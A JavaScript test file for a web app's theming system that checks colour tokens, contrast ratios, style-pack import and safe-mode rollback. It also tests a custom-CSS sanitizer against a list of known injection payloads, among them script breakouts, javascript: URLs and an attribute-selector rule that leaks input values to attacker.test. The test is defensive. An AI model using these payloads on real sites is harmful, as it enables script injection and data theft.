// Copyright (c) 2026 Raymon Yip (MasterYip).
// SPDX-License-Identifier: AGPL-3.0-only
// Run: NODE_OPTIONS="--experimental-vm-modules" node --test tests/js/style_system.test.mjs

import assert from "node:assert/strict";
import { test } from "node:test";
import {
  DEFAULT_ACCENT_SOFT,
  contrast,
  deriveAccent2,
  deriveAccentSoft,
  onColor,
  paletteTokens,
} from "../../ark_studio/web/js/appearance.js";
import { softTokens, contrastRatio } from "../../ark_studio/web/js/dark-soft.js";
import {
  MAX_CUSTOM_CSS_BYTES,
  STYLE_SCHEMA_VERSION,
  exportStylePack,
  importStylePack,
  normalizeStyleConfig,
  validateCustomCss,
} from "../../ark_studio/web/js/style-tokens-model.js";
import {
  CUSTOM_STYLE_EL_ID,
  RECOVERY_HOST_ID,
  STYLE_BOOT_CACHE_KEY,
  applyEffectiveStyle,
  checkCriticalUiHealth,
  initStyleSystem,
  isSafeStyleActive,
  isSafeStyleUrl,
  resumeCustomStyle,
  suspendCustomStyle,
} from "../../ark_studio/web/js/style-system.js";
import {
  mergeOverrides,
  normalizeOverrides,
  resolveAppearance,
} from "../../ark_studio/web/js/appearance-overrides.js";

function createMockEnv({ search = "", hiddenSelector = null } = {}) {
  const props = {};
  const attrs = {};
  const elementsById = new Map();
  const bodyChildren = [];
  const headChildren = [];
  const listeners = new Map();
  const storageMap = new Map();

  const makeEl = (tag, id = "") => {
    const el = {
      tagName: tag.toUpperCase(),
      id,
      className: "",
      textContent: "",
      dataset: {},
      hidden: false,
      attributes: {},
      children: [],
      shadowRoot: null,
      style: {
        colorScheme: "",
        setProperty(k, v) { props[k] = v; },
        removeProperty(k) { delete props[k]; },
        getPropertyValue(k) { return props[k] || ""; },
      },
      setAttribute(k, v) { this.attributes[k] = String(v); },
      getAttribute(k) { return this.attributes[k] ?? null; },
      append(...nodes) { this.children.push(...nodes); },
      appendChild(node) {
        this.children.push(node);
        if (node.id) elementsById.set(node.id, node);
        return node;
      },
      remove() {
        if (this.id) elementsById.delete(this.id);
      },
      addEventListener(type, fn) {
        if (!listeners.has(type)) listeners.set(type, []);
        listeners.get(type).push(fn);
      },
      attachShadow() {
        this.shadowRoot = makeEl("shadow-root");
        return this.shadowRoot;
      },
      getBoundingClientRect() {
        return { width: 1200, height: 60 };
      },
    };
    if (id) elementsById.set(id, el);
    return el;
  };

  const root = makeEl("html");
  root.dataset = { theme: "light" };
  root.lang = "en";
  const head = makeEl("head");
  const body = makeEl("body");
  const topbar = makeEl("header", "topbar");
  const appEl = makeEl("main", "app");
  body.appendChild(topbar);
  body.appendChild(appEl);

  const doc = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => makeEl(tag),
    getElementById: (id) => elementsById.get(id) || null,
    querySelector: (sel) => {
      if (sel === "#topbar") return topbar;
      if (sel === "#app") return appEl;
      if (sel === 'meta[name="theme-color"]') return null;
      return null;
    },
    addEventListener: () => {},
  };

  const winEvents = [];
  const winListeners = new Map();
  const win = {
    addEventListener(type, fn) {
      if (!winListeners.has(type)) winListeners.set(type, []);
      winListeners.get(type).push(fn);
    },
    dispatchEvent(ev) {
      winEvents.push(ev);
      for (const fn of winListeners.get(ev.type) || []) fn(ev);
    },
  };

  const storage = {
    getItem: (k) => (storageMap.has(k) ? storageMap.get(k) : null),
    setItem: (k, v) => { storageMap.set(k, String(v)); },
    removeItem: (k) => { storageMap.delete(k); },
  };

  const prev = {
    document: globalThis.document,
    window: globalThis.window,
    localStorage: globalThis.localStorage,
    getComputedStyle: globalThis.getComputedStyle,
    CustomEvent: globalThis.CustomEvent,
    requestAnimationFrame: globalThis.requestAnimationFrame,
  };

  globalThis.document = doc;
  globalThis.window = win;
  globalThis.localStorage = storage;
  globalThis.CustomEvent = class CustomEvent {
    constructor(type, init = {}) { this.type = type; this.detail = init.detail; }
  };
  globalThis.requestAnimationFrame = (cb) => cb();
  globalThis.getComputedStyle = (el) => {
    if (el === root) {
      return { getPropertyValue: (k) => props[k] || "" };
    }
    if (hiddenSelector && ((hiddenSelector === "#topbar" && el === topbar) || (hiddenSelector === "#app" && el === appEl))) {
      return { display: "none", visibility: "visible", opacity: "1" };
    }
    return { display: "block", visibility: "visible", opacity: "1" };
  };

  return {
    root, doc, win, props, attrs, storageMap, winEvents, winListeners, headChildren, bodyChildren,
    restore() {
      for (const [k, v] of Object.entries(prev)) {
        if (v === undefined) delete globalThis[k];
        else globalThis[k] = v;
      }
    },
  };
}

test("RC-1 fix: custom accent #10b981 has zero default-blue leak and clean onColor ink", () => {
  const lightCustomWithStaleBlue = {
    preset: "custom",
    accent: "#10b981",
    accent2: "#1d4ed8",      // stale default blue from ark-light
    accent_soft: "#eaf1ff",  // stale default blue from ark-light
    background: "#f5f6f8",
    surface: "#ffffff",
    text: "#1a2231",
    muted: "#5b6474",
    line: "#e1e5eb",
    success: "#059669",
    warning: "#b45309",
    danger: "#dc2626",
  };
  const lightTokens = paletteTokens(lightCustomWithStaleBlue);
  assert.equal(lightTokens["--accent"], "#10b981");
  assert.notEqual(lightTokens["--accent-soft"], DEFAULT_ACCENT_SOFT.light, "stale blue accent_soft must be replaced");
  assert.equal(lightTokens["--accent-soft"], deriveAccentSoft("#ffffff", "#10b981", "light"));
  assert.notEqual(lightTokens["--accent-2"], "#1d4ed8", "stale blue accent2 must be replaced");
  assert.equal(lightTokens["--accent-2"], deriveAccent2("#10b981", ["#f5f6f8", "#ffffff"], "light"));
  assert.equal(lightTokens["--btn"], lightTokens["--accent-soft"]);
  assert.equal(lightTokens["--ov-created"], "#10b981");
  assert.equal(lightTokens["--accent-ink"], onColor("#10b981"));
  assert.ok(contrast(lightTokens["--accent-ink"], "#10b981") >= 4.5);
  assert.ok(contrast(lightTokens["--btn-ink"], lightTokens["--btn"]) >= 4.5);

  const darkCustomWithStaleBlue = {
    preset: "custom",
    accent: "#10b981",
    accent2: "#60a5fa",
    accent_soft: "#172554",
    background: "#0f141c",
    surface: "#1d2532",
    text: "#e8eef6",
    muted: "#93a2b6",
    line: "#273243",
    success: "#34d399",
    warning: "#f59e0b",
    danger: "#f87171",
  };
  const darkTokens = paletteTokens(darkCustomWithStaleBlue);
  assert.notEqual(darkTokens["--accent-soft"], DEFAULT_ACCENT_SOFT.dark);
  assert.notEqual(darkTokens["--accent-2"], "#60a5fa");
  assert.equal(darkTokens["--accent-ink"], "#0b1017");
  assert.notEqual(darkTokens["--lane"], darkTokens["--card"], "dark surface ladder keeps --lane distinct from --card");
  assert.notEqual(darkTokens["--bg2"], darkTokens["--bg"], "dark --bg2 recesses below --bg");
  assert.notEqual(darkTokens["--card2"], darkTokens["--card"], "dark --card2 elevates above --card");
});

test("D-0566=A: softTokens recomputes --accent-soft, --btn, --btn-hover, and --accent-ink together", () => {
  const base = {
    "--bg": "#0f141c",
    "--card": "#1d2532",
    "--accent": "#10b981",
    "--ink": "#e8eef6",
  };
  const softened = softTokens((k) => base[k], ["#0f141c", "#1d2532"]);
  assert.ok(softened["--accent"]);
  assert.ok(softened["--accent-soft"]);
  assert.equal(softened["--btn"], softened["--accent-soft"]);
  assert.ok(softened["--btn-hover"]);
  assert.ok(softened["--btn-ink"]);
  assert.ok(softened["--accent-ink"] === "#ffffff" || softened["--accent-ink"] === "#0b1017");
  assert.ok(contrastRatio(softened["--accent-ink"], softened["--accent"]) >= 4.5);
  assert.ok(contrastRatio(softened["--btn-ink"], softened["--btn"]) >= 4.5);
});

test("D-0563=A: Custom CSS sanitizer blocks dangerous constructs and allows safe personal CSS", () => {
  const valid = validateCustomCss(`
    /* clean personal overrides */
    :root { --radius-lg: 14px; }
    .hero { background-image: url("data:image/png;base64,iVBORw0KGgo="); }
    .mark { background-image: url(./brand/ark-mark.svg); }
  `);
  assert.equal(valid.ok, true);
  assert.equal(valid.error, "");

  const blockedSamples = [
    "@import url('https://fonts.googleapis.com/css2?family=Inter');",
    "@im/**/port 'foo.css';",
    "@\\69 mport 'foo.css';",
    "@charset \"utf-8\";",
    ".a { width: expression(alert(1)); }",
    ".a { -moz-binding: url(./x.xml); }",
    ".a { behavior: url(./x.htc); }",
    ".a { background: url(javascript:alert(1)); }",
    ".a { background: url(vbscript:msgbox(1)); }",
    "body { color: red; } </style><script>alert(1)</script>",
    "input[value^=\"a\"] { background: url(https://attacker.test/a); }",
    ".a { background: url(http://attacker.test/a.png); }",
    ".a { background: url(//attacker.test/a.png); }",
    ".a { background: url(data:text/html,<script>); }",
    ".a { background: url(./../secret.png); }",
    ".a { color: red;",
    ".a { color: red; } }",
    "/* unclosed comment",
    ".a { content: \"unclosed; }",
    ".a { color: red;\x00 }",
  ];
  for (const sample of blockedSamples) {
    const res = validateCustomCss(sample);
    assert.equal(res.ok, false, `Expected CSS to be blocked: ${sample}`);
  }
  const oversized = ".x{" + "a:1;".repeat(9000) + "}";
  assert.ok(Buffer.byteLength(oversized, "utf8") > MAX_CUSTOM_CSS_BYTES);
  assert.equal(validateCustomCss(oversized).ok, false);
});

test("Layer 4: ark.style.v1 export/import roundtrip & WCAG contrast warning check", () => {
  const pack = exportStylePack({
    meta: { id: "warm-studio", name: "Warm Ink Studio", author: "Tester" },
    style: {
      preset: "editorial-paper",
      dark_soft_mode: "off",
      tokens: { font_preset: "editorial", radius_scale: "small", density: "comfortable", border_width: 1.5 },
      custom_css: ".page-title { letter-spacing: -0.02em; }",
    },
    palette: {
      enabled: true,
      light: { preset: "custom", accent: "#b44a22", background: "#f8f4ec", surface: "#fffdf8", text: "#231d18", muted: "#62584e", line: "#e2d9cb" },
      dark: { preset: "custom", accent: "#e27d5f", background: "#171412", surface: "#221d19", text: "#f1ebe2", muted: "#a69c90", line: "#383029" },
    },
  });
  assert.equal(pack.schema, STYLE_SCHEMA_VERSION);
  const imported = importStylePack(JSON.stringify(pack));
  assert.equal(imported.ok, true);
  assert.equal(imported.style.preset, "editorial-paper");
  assert.equal(imported.style.dark_soft_mode, "off");
  assert.equal(imported.style.tokens.border_width, 1.5);
  assert.equal(imported.warnings.length, 0);

  // Low contrast palette surfaces a WCAG warning without crashing import.
  const lowContrast = importStylePack({
    schema: STYLE_SCHEMA_VERSION,
    base_preset: "ark-classic",
    tokens: { border_width: "1px" },
    palette: {
      enabled: true,
      light: { background: "#ffffff", surface: "#ffffff", text: "#dddddd", accent: "#eeeeee" },
      dark: { background: "#000000", surface: "#000000", text: "#222222", accent: "#111111" },
    },
  });
  assert.equal(lowContrast.ok, true);
  assert.ok(lowContrast.warnings.length >= 2, "expected WCAG contrast warnings");

  // Unsafe CSS inside pack is rejected.
  const unsafePack = importStylePack({
    schema: STYLE_SCHEMA_VERSION,
    base_preset: "ark-classic",
    custom_css: "@import url('https://evil.test/x.css');",
  });
  assert.equal(unsafePack.ok, false);
});

test("Escape hatches: ?safe-style=1, DOM visibility rollback, Ctrl+Alt+Shift+0, boot cache, and theme event", () => {
  assert.equal(isSafeStyleUrl("?safe-style=1"), true);
  assert.equal(isSafeStyleUrl("?foo=bar&safe=1"), true);
  assert.equal(isSafeStyleUrl("?foo=bar"), false);

  const env = createMockEnv();
  try {
    // 1. Apply non-Classic preset with custom CSS -> injects via textContent, writes boot cache, dispatches ark:theme-applied.
    const res = applyEffectiveStyle({
      style: { preset: "terminal-mono", dark_soft_mode: "inherit", custom_css: ".sf-card { border-width: 2px; }" },
      palette: null,
      doc: env.doc,
    });
    assert.equal(res.ok, true);
    assert.equal(env.root.dataset.stylePreset, "terminal-mono");
    assert.equal(env.doc.getElementById(CUSTOM_STYLE_EL_ID)?.textContent, ".sf-card { border-width: 2px; }");
    assert.ok(env.winEvents.some((e) => e.type === "ark:theme-applied"), "must dispatch ark:theme-applied");
    const bootCache = JSON.parse(env.storageMap.get(STYLE_BOOT_CACHE_KEY) || "null");
    assert.equal(bootCache?.preset, "terminal-mono");
    assert.match(bootCache?.entry?.accent || "", /^#[0-9a-f]{6}$/i);

    // 2. Dark mode under non-Classic preset preserves accent saturation by default (D-0566=A).
    env.root.dataset.theme = "dark";
    applyEffectiveStyle({ style: { preset: "terminal-mono", dark_soft_mode: "inherit" }, palette: null, doc: env.doc });
    assert.equal(env.root.dataset.darkSoft, "off");
    assert.equal(env.props["--accent"], "#10b981");

    // 3. Explicit dark_soft_mode="on" softens accent & recomputes --accent-soft + --btn.
    applyEffectiveStyle({ style: { preset: "terminal-mono", dark_soft_mode: "on" }, palette: null, doc: env.doc });
    assert.equal(env.root.dataset.darkSoft, "on");
    assert.notEqual(env.props["--accent"], "#10b981");
    assert.ok(env.props["--accent-soft"]);

    // 4. Suspend via safe-style (simulating ?safe-style=1 / Ctrl+Alt+Shift+0) clears CSS and mounts Shadow DOM recovery bar.
    suspendCustomStyle("?safe-style=1", { doc: env.doc });
    assert.equal(isSafeStyleActive(), true);
    assert.equal(env.root.dataset.safeStyle, "1");
    assert.equal(env.doc.getElementById(CUSTOM_STYLE_EL_ID)?.textContent, "");
    const host = env.doc.getElementById(RECOVERY_HOST_ID);
    assert.ok(host && host.shadowRoot, "recovery banner must mount in Shadow DOM");

    // 5. Resume restores style and removes recovery banner.
    resumeCustomStyle({ doc: env.doc });
    assert.equal(isSafeStyleActive(), false);
    assert.equal(env.doc.getElementById(RECOVERY_HOST_ID), null);

    // 6. Boot with ?safe-style=1 engages safe mode cleanly.
    const boot = initStyleSystem({ doc: env.doc, win: env.win, search: "?safe-style=1" });
    assert.equal(boot.safeStyle, true);
    assert.ok(env.doc.getElementById(RECOVERY_HOST_ID));
    resumeCustomStyle({ doc: env.doc });
  } finally {
    env.restore();
  }

  // 7. DOM visibility health check auto-rolls back when custom CSS hides #topbar.
  const hiddenEnv = createMockEnv({ hiddenSelector: "#topbar" });
  try {
    let rolledBackReason = "";
    assert.equal(checkCriticalUiHealth(hiddenEnv.doc).ok, false);
    applyEffectiveStyle({
      style: { preset: "ark-classic", custom_css: "#topbar { display: none !important; }" },
      doc: hiddenEnv.doc,
      onRollback: (h) => { rolledBackReason = h.reason; },
    });
    assert.match(rolledBackReason, /#topbar/);
    assert.equal(hiddenEnv.doc.getElementById(CUSTOM_STYLE_EL_ID)?.textContent, "", "rolled back CSS must be cleared");
    assert.ok(hiddenEnv.doc.getElementById(RECOVERY_HOST_ID), "rollback must surface Shadow DOM recovery bar");
  } finally {
    hiddenEnv.restore();
  }
});

test("appearance-overrides stores personal style without altering OVERRIDE_GROUPS or omitting default", () => {
  assert.equal(normalizeStyleConfig({ preset: "ark-classic", dark_soft_mode: "inherit", tokens: {}, custom_css: "" }), null);
  assert.deepEqual(normalizeOverrides({ style: { preset: "ark-classic" } }), {});
  const merged = mergeOverrides({}, { style: { preset: "soft-glass", tokens: { surface_blur: 14 } } });
  assert.equal(merged.style?.preset, "soft-glass");
  const effective = resolveAppearance({}, merged);
  assert.equal(effective.style?.preset, "soft-glass");
  assert.deepEqual(Object.keys(effective.source), ["palette", "graph", "arrows", "graph_display"]);
  assert.deepEqual(mergeOverrides(merged, { style: null }), {});
});
